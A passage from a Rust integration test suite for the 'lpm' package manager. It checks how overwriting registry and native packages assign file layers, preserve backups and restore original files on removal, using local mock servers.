            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    std::fs::remove_dir_all(p2.path().join(".lpm/added-source-backups")).unwrap();

    // 1) No-op re-add succeeds cleanly.
    lpm(&p2)
        .args(["add", "@t/b", "--yes", "--no-install-deps", "--no-skills"])
        .assert()
        .success();
    // 2) In-place update succeeds cleanly.
    *b_files.lock().unwrap() =
        json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// X2\n" }]);
    lpm(&p2)
        .args(["add", "@t/b", "--yes", "--no-install-deps", "--no-skills"])
        .assert()
        .success();
    assert_eq!(p2.read_file("src/components/ui/shared.tsx"), "// X2\n");
    // 3) Stale drop of Elsewhere Overwrite predicts `preserve` in dry-run and
    //    succeeds by preserving the file on disk without ENOENT.
    *b_files.lock().unwrap() =
        json!([{ "path": "ui/b-only.tsx", "type": "registry:ui", "content": "// B\n" }]);
    let dry = lpm(&p2)
        .args([
            "add",
            "@t/b",
            "--dry-run",
            "--json",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .output()
        .unwrap();
    assert!(dry.status.success());
    let dry_json: serde_json::Value = serde_json::from_slice(&dry.stdout).unwrap();
    assert_eq!(
        dry_json["stale_files"][0]["action"], "preserve",
        "dry-run must predict preserve when overwrite backup is Elsewhere: {dry_json}"
    );
    lpm(&p2)
        .args(["add", "@t/b", "--yes", "--no-install-deps", "--no-skills"])
        .assert()
        .success();
    assert_eq!(p2.read_file("src/components/ui/shared.tsx"), "// X2\n");
}

#[tokio::test]
async fn backfill_preserves_pre_v4_overwrite_cycles_and_repeated_digest_create_roots() {
    use sha2::{Digest as _, Sha256};

    let sha_digest = |bytes: &[u8]| format!("sha256-{}", hex::encode(Sha256::digest(bytes)));
    let backup_rel = |pkg: &str, path: &str| {
        let mut hasher = Sha256::new();
        hasher.update(pkg.as_bytes());
        hasher.update([0]);
        hasher.update(path.as_bytes());
        format!(
            ".lpm/added-source-backups/{}.bak",
            hex::encode(hasher.finalize())
        )
    };
    let shadcn_server = MockServer::start().await;
    Mock::given(method("GET"))
        .and(path("/r/top.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "top",
            "type": "registry:ui",
            "files": [{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// Z\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    let u_d = sha_digest(b"// U\n");
    let x_d = sha_digest(b"// X\n");
    let y_d = sha_digest(b"// Y\n");

    // Part A: Pre-v4 overwrite cycle: U -> native-a(X, bak=U) -> native-b(U, bak=X),
    // disk = U, then shadcn @t/top --force (Z). Backfill must assign native-a=1,
    // native-b=2 (NOT inverted!), and removing top, a, b restores U.
    let p1 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p1,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    p1.write_file("src/components/ui/shared.tsx", "// U\n");
    p1.write_file(
        &backup_rel("native-a", "src/components/ui/shared.tsx"),
        "// U\n",
    );
    p1.write_file(
        &backup_rel("native-b", "src/components/ui/shared.tsx"),
        "// X\n",
    );
    p1.write_file(
        "lpm-sources.json",
        &serde_json::to_string_pretty(&json!({
            "schemaVersion": 1,
            "packages": {
                "native-a": {
                    "version": "1.0.0",
                    "files": {
                        "src/components/ui/shared.tsx": {
                            "source": "shared.tsx",
                            "digest": x_d,
                            "action": "overwrite",
                            "originalDigest": u_d
                        }
                    }
                },
                "native-b": {
                    "version": "1.0.0",
                    "files": {
                        "src/components/ui/shared.tsx": {
                            "source": "shared.tsx",
                            "digest": u_d,
                            "action": "overwrite",
                            "originalDigest": x_d
                        }
                    }
                }
            }
        }))
        .unwrap(),
    );
    lpm(&p1)
        .args([
            "add",
            "@t/top",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    let st1: serde_json::Value = serde_json::from_str(&p1.read_file("lpm-sources.json")).unwrap();
    assert_eq!(
        st1["packages"]["native-a"]["files"]["src/components/ui/shared.tsx"]["layer"],
        json!(1),
        "cycle bottom native-a must get layer 1: {st1}"
    );
    assert_eq!(
        st1["packages"]["native-b"]["files"]["src/components/ui/shared.tsx"]["layer"],
        json!(2),
        "cycle top native-b (matching live disk) must get layer 2: {st1}"
    );
    for pkg in ["@t/top", "native-a", "native-b"] {
        lpm(&p1).args(["remove", pkg]).assert().success();
    }
    assert_eq!(p1.read_file("src/components/ui/shared.tsx"), "// U\n");
    assert!(!p1.file_exists("lpm-sources.json"));

    // Part B: Pre-v4 repeated-digest Create root: a(Create X) -> b(Ow X->Y) -> c(Ow Y->X),
    // disk = X, then shadcn @t/top --force (Z). Backfill must NOT fold `a` into `c`.
    let p2 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p2,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    p2.write_file("src/components/ui/shared.tsx", "// X\n");
    p2.write_file(
        &backup_rel("native-b", "src/components/ui/shared.tsx"),
        "// X\n",
    );
    p2.write_file(
        &backup_rel("native-c", "src/components/ui/shared.tsx"),
        "// Y\n",
    );
    p2.write_file(
        "lpm-sources.json",
        &serde_json::to_string_pretty(&json!({
            "schemaVersion": 1,
            "packages": {
                "native-a": {
                    "version": "1.0.0",
                    "files": {
                        "src/components/ui/shared.tsx": {
                            "source": "shared.tsx",
                            "digest": x_d,
                            "action": "create"
                        }
                    }
                },
                "native-b": {
                    "version": "1.0.0",
                    "files": {
                        "src/components/ui/shared.tsx": {
                            "source": "shared.tsx",
                            "digest": y_d,
                            "action": "overwrite",
                            "originalDigest": x_d
                        }
                    }
                },
                "native-c": {
                    "version": "1.0.0",
                    "files": {
                        "src/components/ui/shared.tsx": {
                            "source": "shared.tsx",
                            "digest": x_d,
                            "action": "overwrite",
                            "originalDigest": y_d
                        }
                    }
                }
            }
        }))
        .unwrap(),
    );
    lpm(&p2)
        .args([
            "add",
            "@t/top",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    for pkg in ["@t/top", "native-c", "native-b", "native-a"] {
        lpm(&p2).args(["remove", pkg]).assert().success();
    }
    assert!(
        !p2.file_exists("src/components/ui/shared.tsx"),
        "removing all four packages must delete shared.tsx cleanly"
    );
    assert!(!p2.file_exists("lpm-sources.json"));

    // Part C: Pre-v4 native Create(X) + native self-same Overwrite(X->X) must not merge onto layer 1.
    let p3 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p3,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    p3.write_file("src/components/ui/shared.tsx", "// X\n");
    p3.write_file(
        &backup_rel("native-b", "src/components/ui/shared.tsx"),
        "// X\n",
    );
    p3.write_file(
        "lpm-sources.json",
        &serde_json::to_string_pretty(&json!({
            "schemaVersion": 1,
            "packages": {
                "native-a": {
                    "version": "1.0.0",
                    "files": {
                        "src/components/ui/shared.tsx": {
                            "source": "shared.tsx",
                            "digest": x_d,
                            "action": "create"
                        }
                    }
                },
                "native-b": {
                    "version": "1.0.0",
                    "files": {
                        "src/components/ui/shared.tsx": {
                            "source": "shared.tsx",
                            "digest": x_d,
                            "action": "overwrite",
                            "originalDigest": x_d
                        }
                    }
                }
            }
        }))
        .unwrap(),
    );
    lpm(&p3)
        .args([
            "add",
            "@t/top",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    for pkg in ["@t/top", "native-b", "native-a"] {
        lpm(&p3).args(["remove", pkg]).assert().success();
    }
    assert!(
        !p3.file_exists("src/components/ui/shared.tsx"),
        "native Create + native self-same Overwrite must delete shared.tsx on full remove"
    );
    assert!(!p3.file_exists("lpm-sources.json"));
}

#[tokio::test]
async fn relinking_over_create_layer_and_same_backup_elsewhere_preserves_user_original() {
    let shadcn_server = MockServer::start().await;
    let a_content = std::sync::Arc::new(std::sync::Mutex::new("// X\n".to_string()));
    let ac = a_content.clone();
    Mock::given(method("GET"))
        .and(path("/r/a.json"))
        .respond_with(move |_req: &wiremock::Request| {
            ResponseTemplate::new(200).set_body_json(json!({
                "name": "a",
                "type": "registry:ui",
                "files": [{ "path": "ui/shared.tsx", "type": "registry:ui", "content": *ac.lock().unwrap() }]
            }))
        })
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/b.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "b",
            "type": "registry:ui",
            "files": [{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// Y\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    // Part A: U -> A(X, L=1), delete disk, B(Y, Create, L=2), then add A --force (Z).
    // Relinking A must hand U's backup to B instead of retiring it!
    let p1 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p1,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    p1.write_file("src/components/ui/shared.tsx", "// U\n");
    lpm(&p1)
        .args([
            "add",
            "@t/a",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    std::fs::remove_file(p1.path().join("src/components/ui/shared.tsx")).unwrap();
    lpm(&p1)
        .args(["add", "@t/b", "--yes", "--no-install-deps", "--no-skills"])
        .assert()
        .success();
    *a_content.lock().unwrap() = "// Z\n".to_string();
    lpm(&p1)
        .args([
            "add",
            "@t/a",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&p1).args(["remove", "@t/a"]).assert().success();
    lpm(&p1).args(["remove", "@t/b"]).assert().success();
    assert_eq!(
        p1.read_file("src/components/ui/shared.tsx"),
        "// U\n",
        "relinking Overwrite over Create layer must preserve user original U"
    );
    assert!(!p1.file_exists("lpm-sources.json"));

    // Part B: U -> A(X, L=1, Here), manually revert disk to U, B(Y, L=2, Elsewhere),
    // then add A --force (Z). Relinking A must hand its local copy of U to B!
    *a_content.lock().unwrap() = "// X\n".to_string();
    let p2 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p2,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    p2.write_file("src/components/ui/shared.tsx", "// U\n");
    lpm(&p2)
        .args([
            "add",
            "@t/a",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    p2.write_file("src/components/ui/shared.tsx", "// U\n");
    lpm(&p2)
        .args([
            "add",
            "@t/b",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    // Delete ONLY @t/b's backup so @t/b is Elsewhere while @t/a holds the sole local copy of U.
    use sha2::{Digest as _, Sha256};
    let mut h = Sha256::new();
    h.update(b"@t/b");
    h.update([0]);
    h.update(b"src/components/ui/shared.tsx");
    std::fs::remove_file(p2.path().join(format!(
        ".lpm/added-source-backups/{}.bak",
        hex::encode(h.finalize())
    )))
    .unwrap();
    *a_content.lock().unwrap() = "// Z\n".to_string();
    lpm(&p2)
        .args([
            "add",
            "@t/a",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&p2).args(["remove", "@t/a"]).assert().success();
    lpm(&p2).args(["remove", "@t/b"]).assert().success();
    assert_eq!(
        p2.read_file("src/components/ui/shared.tsx"),
        "// U\n",
        "relinking lower layer holding sole local copy of shared backup must transfer it to upper Elsewhere layer"
    );
    assert!(!p2.file_exists("lpm-sources.json"));
}

#[tokio::test]
async fn deleted_and_transferred_case_aliases_preserve_layer_stack_on_case_insensitive_fs() {
    let probe = TempProject::empty(r#"{"name":"probe","version":"1.0.0"}"#);
    probe.write_file("probe.txt", "1");
    if !probe.path().join("PROBE.TXT").exists() {
        return;
    }

    let shadcn_server = MockServer::start().await;
    let a_files = std::sync::Arc::new(std::sync::Mutex::new(
        json!([{ "path": "ui/Button.tsx", "type": "registry:ui", "content": "// A\n" }]),
    ));
    let b_files = std::sync::Arc::new(std::sync::Mutex::new(
        json!([{ "path": "ui/button.tsx", "type": "registry:ui", "content": "// B\n" }]),
    ));
    let c_files = std::sync::Arc::new(std::sync::Mutex::new(
        json!([{ "path": "ui/button.tsx", "type": "registry:ui", "content": "// C\n" }]),
    ));
    for (name, store) in [
        ("a", a_files.clone()),
        ("b", b_files.clone()),
        ("c", c_files.clone()),
    ] {
        Mock::given(method("GET"))
            .and(path(format!("/r/{name}.json")))
            .respond_with(move |_req: &wiremock::Request| {
                ResponseTemplate::new(200).set_body_json(json!({
                    "name": name,
                    "type": "registry:ui",
                    "files": *store.lock().unwrap()
                }))
            })
            .mount(&shadcn_server)
            .await;
    }

    // Part A: Deleted case alias (`Button.tsx` -> delete -> `button.tsx`) must assign layer 2.
    let p1 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p1,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    p1.write_file("src/components/ui/Button.tsx", "// U\n");
    lpm(&p1)
        .args([
            "add",
            "@t/a",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    std::fs::remove_file(p1.path().join("src/components/ui/Button.tsx")).unwrap();
    lpm(&p1)
        .args(["add", "@t/b", "--yes", "--no-install-deps", "--no-skills"])
        .assert()
        .success();
    let st1: serde_json::Value = serde_json::from_str(&p1.read_file("lpm-sources.json")).unwrap();
    assert_eq!(
        st1["packages"]["@t/b"]["files"]["src/components/ui/button.tsx"]["layer"],
        json!(2),
        "recreating deleted file under different casing must assign layer 2: {st1}"
    );
    lpm(&p1).args(["remove", "@t/b"]).assert().success();
    lpm(&p1).args(["remove", "@t/a"]).assert().success();
    assert_eq!(p1.read_file("src/components/ui/Button.tsx"), "// U\n");
    assert!(!p1.file_exists("lpm-sources.json"));

    // Part B: `find_transferred_previous_file` must rank higher-layer case alias
    // `B(Button.tsx, L=2)` above lower-layer exact path `A(button.tsx, L=1)`.
    *a_files.lock().unwrap() =
        json!([{ "path": "ui/button.tsx", "type": "registry:ui", "content": "// D1\n" }]);
    *b_files.lock().unwrap() =
        json!([{ "path": "ui/Button.tsx", "type": "registry:ui", "content": "// D2\n" }]);
    *c_files.lock().unwrap() =
        json!([{ "path": "ui/button.tsx", "type": "registry:ui", "content": "// D3\n" }]);
    let p2 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p2,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    lpm(&p2)
        .args(["add", "@t/a", "--yes", "--no-install-deps", "--no-skills"])
        .assert()
        .success();
    lpm(&p2)
        .args([
            "add",
            "@t/b",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    *a_files.lock().unwrap() =
        json!([{ "path": "ui/a-only.tsx", "type": "registry:ui", "content": "// A\n" }]);
    *b_files.lock().unwrap() =
        json!([{ "path": "ui/b-only.tsx", "type": "registry:ui", "content": "// B\n" }]);
    lpm(&p2)
        .args([
            "add",
            "@t/a",
            "@t/b",
            "@t/c",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    assert_eq!(
        p2.read_file("src/components/ui/button.tsx"),
        "// D3\n",
        "transfer must pick higher-layer case alias @t/b instead of lower-layer exact @t/a"
    );
}

#[tokio::test]
async fn cascade_missing_delete_and_native_dry_run_shadowing_and_corrupt_dry_run_behave_cleanly() {
    let lpm_mock = MockRegistry::start().await;
    let pkg = "native-shadow-pkg";
    let tgz_v1 = crate::support::mock_registry::make_tarball_with_files(
        pkg,
        "1.0.0",
        &[
            (
                "lpm.config.json",
                br#"{"ecosystem":"js","files":[{"src":"shared.tsx"}]}"#,
            ),
            ("shared.tsx", b"// X\n"),
        ],
    );
    let tgz_v2 = crate::support::mock_registry::make_tarball_with_files(
        pkg,
        "2.0.0",
        &[
            (
                "lpm.config.json",
                br#"{"ecosystem":"js","files":[{"src":"shared.tsx"}]}"#,
            ),
            ("shared.tsx", b"// Z\n"),
        ],
    );
    lpm_mock
        .with_package_metadata_and_tarballs(
            pkg,
            json!({
                "name": pkg,
                "dist-tags": { "latest": "2.0.0" },
                "versions": {
                    "1.0.0": {
                        "name": pkg,
                        "version": "1.0.0",
                        "dist": {
                            "tarball": lpm_mock.tarball_url(pkg, "1.0.0"),
                            "integrity": crate::support::mock_registry::compute_integrity(&tgz_v1)
                        }
                    },
                    "2.0.0": {
                        "name": pkg,
                        "version": "2.0.0",
                        "dist": {
                            "tarball": lpm_mock.tarball_url(pkg, "2.0.0"),
                            "integrity": crate::support::mock_registry::compute_integrity(&tgz_v2)
                        }
                    }
                }
            }),
            &[("1.0.0", tgz_v1), ("2.0.0", tgz_v2)],
        )
        .await;

    let shadcn_server = MockServer::start().await;
    let b_content = std::sync::Arc::new(std::sync::Mutex::new("// Y\n".to_string()));
    let bc = b_content.clone();
    Mock::given(method("GET"))
        .and(path("/r/b.json"))
        .respond_with(move |_req: &wiremock::Request| {
            ResponseTemplate::new(200).set_body_json(json!({
                "name": "b",
                "type": "registry:ui",
                "files": [{ "path": "ui/shared.tsx", "type": "registry:ui", "content": *bc.lock().unwrap() }]
            }))
        })
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/mid.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "mid",
            "type": "registry:ui",
            "files": [{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// M\n" }]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/top.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "top",
            "type": "registry:ui",
            "files": [{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// T\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    // Part A: Cascaded Restored -> Deleted on an already-missing disk file must
    // succeed cleanly without ENOENT!
    let p1 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p1,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    lpm(&p1)
        .args(["add", "@t/mid", "--yes", "--no-install-deps", "--no-skills"])
        .assert()
        .success();
    lpm(&p1)
        .args([
            "add",
            "@t/top",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    let mut st1: serde_json::Value =
        serde_json::from_str(&p1.read_file("lpm-sources.json")).unwrap();
    st1["packages"]["@t/mid"]["transitive"] = json!(true);
    st1["packages"]["@t/mid"]["requiredBy"] = json!(["@t/top"]);
    p1.write_file(
        "lpm-sources.json",
        &serde_json::to_string_pretty(&st1).unwrap(),
    );
    std::fs::remove_file(p1.path().join("src/components/ui/shared.tsx")).unwrap();
    lpm(&p1).args(["remove", "@t/top"]).assert().success();
    assert!(!p1.file_exists("src/components/ui/shared.tsx"));
    assert!(!p1.file_exists("lpm-sources.json"));

    // Part B: Native `--dry-run` respects `shadowed_by_higher_layer` (predicts `skip`, matching real add).
    let p2 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &p2,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    crate::support::lpm_with_registry(&p2, &lpm_mock.url())
        .args([
            "add",
            &format!("{pkg}@1.0.0"),
            "--path",
            "src/components/ui",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&p2)
        .args([
            "add",
            "@t/b",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    *b_content.lock().unwrap() = "// X\n".to_string();
    lpm(&p2)
        .args(["add", "@t/b", "--yes", "--no-install-deps", "--no-skills"])
        .assert()
        .success();
    let dry_native = crate::support::lpm_with_registry(&p2, &lpm_mock.url())
        .args([
            "add",
            &format!("{pkg}@2.0.0"),
            "--path",
            "src/components/ui",
            "--dry-run",
            "--json",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .output()
        .unwrap();
    assert!(dry_native.status.success());
    let dry_native_json: serde_json::Value = serde_json::from_slice(&dry_native.stdout).unwrap();
    assert_eq!(
        dry_native_json["files"][0]["action"], "skip",
        "native dry-run must predict skip when shadowed by higher shadcn layer: {dry_native_json}"
    );

    // Part C: Shadcn `--dry-run` fails closed on `u64::MAX` layer overflow and corrupt Overwrite missing originalDigest.
    let mut st2: serde_json::Value =
        serde_json::from_str(&p2.read_file("lpm-sources.json")).unwrap();
    st2["packages"]["@t/b"]["files"]["src/components/ui/shared.tsx"]["layer"] = json!(u64::MAX);
    p2.write_file(
        "lpm-sources.json",
        &serde_json::to_string_pretty(&st2).unwrap(),
    );
    let dry_overflow = lpm(&p2)
        .args([
            "add",
            "@t/top",
            "--force",
            "--dry-run",
            "--json",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .output()
        .unwrap();
    assert!(
        !dry_overflow.status.success(),
        "dry-run must reject u64::MAX layer overflow just like real delivery"
    );
}

#[tokio::test]
async fn legacy_backfill_orders_self_same_middle_create_disjoint_cycles_and_live_tail_correctly() {
    use sha2::{Digest as _, Sha256};

    let digest_of = |s: &str| format!("sha256-{}", hex::encode(Sha256::digest(s.as_bytes())));
    let backup_rel = |pkg: &str, path: &str| {
        let mut h = Sha256::new();
        h.update(pkg.as_bytes());
        h.update([0]);
        h.update(path.as_bytes());
        format!(
            ".lpm/added-source-backups/{}.bak",
            hex::encode(h.finalize())
        )
    };

    let shadcn_server = MockServer::start().await;
    Mock::given(method("GET"))
        .and(path("/r/top.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "top",
            "type": "registry:ui",
            "files": [{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// TOP\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    let path_str = "src/components/ui/shared.tsx";
    let d_u = digest_of("// U\n");
    let d_x = digest_of("// X\n");
    let d_y = digest_of("// Y\n");
    let d_d1 = digest_of("// D1\n");
    let d_d2 = digest_of("// D2\n");
    let d_d3 = digest_of("// D3\n");
    let d_a = digest_of("// A\n");
    let d_b = digest_of("// B\n");
    let d_c = digest_of("// C\n");

    // Part A: Self-same Overwrite `c(X->X)` must sort BEFORE departing `b(X->Y)`
    // even when `b < c` alphabetically.
    {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p.write_file(path_str, "// Y\n");
        let bak_a = backup_rel("na", path_str);
        let bak_c = backup_rel("nc", path_str);
        let bak_b = backup_rel("nb", path_str);
        p.write_file(&bak_a, "// U\n");
        p.write_file(&bak_c, "// X\n");
        p.write_file(&bak_b, "// X\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "na": {
                        "version": "1.0.0",
                        "installPath": "src/components/ui",
                        "files": { path_str: { "source": "shared.tsx", "digest": d_x, "action": "overwrite", "originalDigest": d_u } }
                    },
                    "nc": {
                        "version": "1.0.0",
                        "installPath": "src/components/ui",
                        "files": { path_str: { "source": "shared.tsx", "digest": d_x, "action": "overwrite", "originalDigest": d_x } }
                    },
                    "nb": {
                        "version": "1.0.0",
                        "installPath": "src/components/ui",
                        "files": { path_str: { "source": "shared.tsx", "digest": d_y, "action": "overwrite", "originalDigest": d_x } }
                    }
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(st["packages"]["na"]["files"][path_str]["layer"], json!(1));
        assert_eq!(st["packages"]["nc"]["files"][path_str]["layer"], json!(2));
        assert_eq!(st["packages"]["nb"]["files"][path_str]["layer"], json!(3));
        assert_eq!(
            st["packages"]["@t/top"]["files"][path_str]["layer"],
            json!(4)
        );
        for pkg in ["@t/top", "na", "nb", "nc"] {
            lpm(&p).args(["remove", pkg]).assert().success();
        }
        assert_eq!(p.read_file(path_str), "// U\n");
        assert!(!p.file_exists("lpm-sources.json"));
    }

    // Part B: Middle-layer shadcn `Create(d2)` co-owner in acyclic 3-layer chain
    // `z-base(U->d1) -> beta(d1->d2) + a-coowner(Create d2) -> gamma(d2->d3)` must
    // stay co-located at layer 2 with `beta`, not split to a separate layer.
    {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p.write_file(path_str, "// D3\n");
        let bak_z = backup_rel("@t/z-base", path_str);
        let bak_b = backup_rel("@t/beta", path_str);
        let bak_g = backup_rel("@t/gamma", path_str);
        p.write_file(&bak_z, "// U\n");
        p.write_file(&bak_b, "// D1\n");
        p.write_file(&bak_g, "// D2\n");
        let shadcn_src = |name: &str| {
            json!({
                "kind": "shadcn",
                "url": format!("{}/r/{name}.json", shadcn_server.uri()),
                "itemDigest": digest_of(name),
                "itemName": name
            })
        };
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "@t/z-base": {
                        "version": "1.0.0",
                        "installPath": "src/components/ui",
                        "source": shadcn_src("z-base"),
                        "files": { path_str: { "source": "ui/shared.tsx", "digest": d_d1, "action": "overwrite", "originalDigest": d_u } }
                    },
                    "@t/beta": {
                        "version": "1.0.0",
                        "installPath": "src/components/ui",
                        "source": shadcn_src("beta"),
                        "files": { path_str: { "source": "ui/shared.tsx", "digest": d_d2, "action": "overwrite", "originalDigest": d_d1 } }
                    },
                    "@t/a-coowner": {
                        "version": "1.0.0",
                        "installPath": "src/components/ui",
                        "source": shadcn_src("a-coowner"),
                        "files": { path_str: { "source": "ui/shared.tsx", "digest": d_d2, "action": "create" } }
                    },
                    "@t/gamma": {
                        "version": "1.0.0",
                        "installPath": "src/components/ui",
                        "source": shadcn_src("gamma"),
                        "files": { path_str: { "source": "ui/shared.tsx", "digest": d_d3, "action": "overwrite", "originalDigest": d_d2 } }
                    }
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(
            st["packages"]["@t/z-base"]["files"][path_str]["layer"],
            json!(1)
        );
        assert_eq!(
            st["packages"]["@t/beta"]["files"][path_str]["layer"],
            json!(2)
        );
        assert_eq!(
            st["packages"]["@t/a-coowner"]["files"][path_str]["layer"],
            json!(2)
        );
        assert_eq!(
            st["packages"]["@t/gamma"]["files"][path_str]["layer"],
            json!(3)
        );
        assert_eq!(
            st["packages"]["@t/top"]["files"][path_str]["layer"],
            json!(4)
        );
        for pkg in ["@t/top", "@t/gamma", "@t/beta", "@t/a-coowner", "@t/z-base"] {
            lpm(&p).args(["remove", pkg]).assert().success();
        }
        assert_eq!(p.read_file(path_str), "// U\n");
        assert!(!p.file_exists("lpm-sources.json"));
    }

    // Part C: Cycle + live tail (`a: A->B`, `b: B->A`, `c: A->C`, disk = `C`)
    // must place the live tail `c` at layer 3 (above the cycle), never layer 1.
    {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p.write_file(path_str, "// C\n");
        let bak_a = backup_rel("ca", path_str);
        let bak_b = backup_rel("cb", path_str);
        let bak_c = backup_rel("cc", path_str);
        p.write_file(&bak_a, "// A\n");
        p.write_file(&bak_b, "// B\n");
        p.write_file(&bak_c, "// A\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "ca": {
                        "version": "1.0.0",
                        "installPath": "src/components/ui",
                        "files": { path_str: { "source": "shared.tsx", "digest": d_b, "action": "overwrite", "originalDigest": d_a } }
                    },
                    "cb": {
                        "version": "1.0.0",
                        "installPath": "src/components/ui",
                        "files": { path_str: { "source": "shared.tsx", "digest": d_a, "action": "overwrite", "originalDigest": d_b } }
                    },
                    "cc": {
                        "version": "1.0.0",
                        "installPath": "src/components/ui",
                        "files": { path_str: { "source": "shared.tsx", "digest": d_c, "action": "overwrite", "originalDigest": d_a } }
                    }
                }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(st["packages"]["ca"]["files"][path_str]["layer"], json!(1));
        assert_eq!(st["packages"]["cb"]["files"][path_str]["layer"], json!(2));
        assert_eq!(st["packages"]["cc"]["files"][path_str]["layer"], json!(3));
        assert_eq!(
            st["packages"]["@t/top"]["files"][path_str]["layer"],
            json!(4)
        );
    }

    // Part D: Two disjoint cycles (`dead: X<->Y` + `live: A<->B`, disk = `A`)
    // must emit the dead cycle before the live cycle so `live-top(B->A)` lands at layer 4.
    {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
